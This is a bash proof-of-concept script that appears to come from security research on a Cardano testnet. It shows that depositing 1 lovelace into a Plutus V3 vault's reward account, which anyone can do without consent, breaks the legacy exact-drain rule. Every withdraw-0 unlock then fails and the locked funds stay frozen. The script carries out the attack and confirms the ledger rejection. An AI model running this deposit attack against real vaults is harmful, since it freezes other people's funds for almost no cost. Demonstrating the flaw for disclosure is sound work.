#!/usr/bin/env bash
# Scenario 2 — the DoS.
#
# Dijkstra lets ANYONE deposit lovelace straight into ANY registered reward
# account (--direct-deposit, no consent). Dijkstra also keeps the legacy
# "exact-drain" rule: a transaction that uses any Plutus <= V3 script is in
# legacy mode, so its top-level reward withdrawal must drain the account
# EXACTLY.
#
# Our vault's spend/withdraw validator is Plutus V3 -> every unlock tx is in
# legacy mode. The withdraw-0 trick relies on withdrawing 0, which is only
# exact when the balance is 0. An attacker deposits 1 lovelace into the vault's
# reward account; now 0 is no longer exact, and EVERY unlock transaction fails.
# The locked funds are frozen. Cost to the attacker: 1 lovelace + a fee.
source "$(dirname "$0")/lib.sh"

VAULT_ADDR="$(cat "$VAULT_ADDR_FILE")"
VAULT_STAKE="$(cat "$VAULT_STAKE_FILE")"

hr "Ensure the vault holds some locked UTxOs"
if [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ]; then
  echo "re-locking 4 UTxOs..."
  lock_vault 4
fi
utxo_json "$VAULT_ADDR" | jq -r 'to_entries[] | "  \(.key)  \(.value.value.lovelace) lovelace"'
echo "reward-account balance: $(vault_reward_balance) lovelace"

hr "Sanity: with balance 0, the withdraw-0 unlock BUILDS fine"
if try_withdraw_spend 0 >/dev/null 2>&1; then
  echo "OK: amount-0 unlock is valid while balance is 0."
else
  echo "unexpected: amount-0 unlock did not build with balance 0"; exit 1
fi

hr "ATTACK: attacker (utxo2) direct-deposits 1 lovelace into the vault reward account"
echo "balance before: $(vault_reward_balance) lovelace"
attacker_direct_deposit 1
for _ in $(seq 1 40); do [ "$(vault_reward_balance)" != "0" ] && break; sleep 1; done
echo "balance after : $(vault_reward_balance) lovelace   <- no longer 0, no consent needed"

hr "Victim retries the withdraw-0 unlock (amount 0) — now REJECTED"
if out="$(try_withdraw_spend 0 2>&1)"; then
  # build succeeded; try to submit to show the ledger rejects it
  CLI transaction sign --tx-file "$WORK/spend.tx.raw" --signing-key-file "$USER_SKEY" \
    --testnet-magic "$MAGIC" --out-file "$WORK/spend.tx.signed"
  out="$(submit "$WORK/spend.tx.signed" 2>&1 || true)"
fi
echo "$out" | grep -oE 'WithdrawalAmountsInexactInLegacyMode|InexactInLegacy|ValueNotConserved[A-Za-z]*|[A-Za-z]*Withdrawal[A-Za-z]*' | sort -u | sed 's/^/  ledger failure: /'
echo
if echo "$out" | grep -qiE 'Inexact|exact'; then
  echo "DoS CONFIRMED: amount-0 unlock is rejected; the legacy exact-drain rule"
  echo "requires withdrawing exactly $(vault_reward_balance) lovelace, not 0."
else
  echo "---- full output ----"; echo "$out"
fi

hr "Vault still fully locked"
echo "vault UTxOs remaining: $(utxo_json "$VAULT_ADDR" | jq 'length')  (none could be spent)"
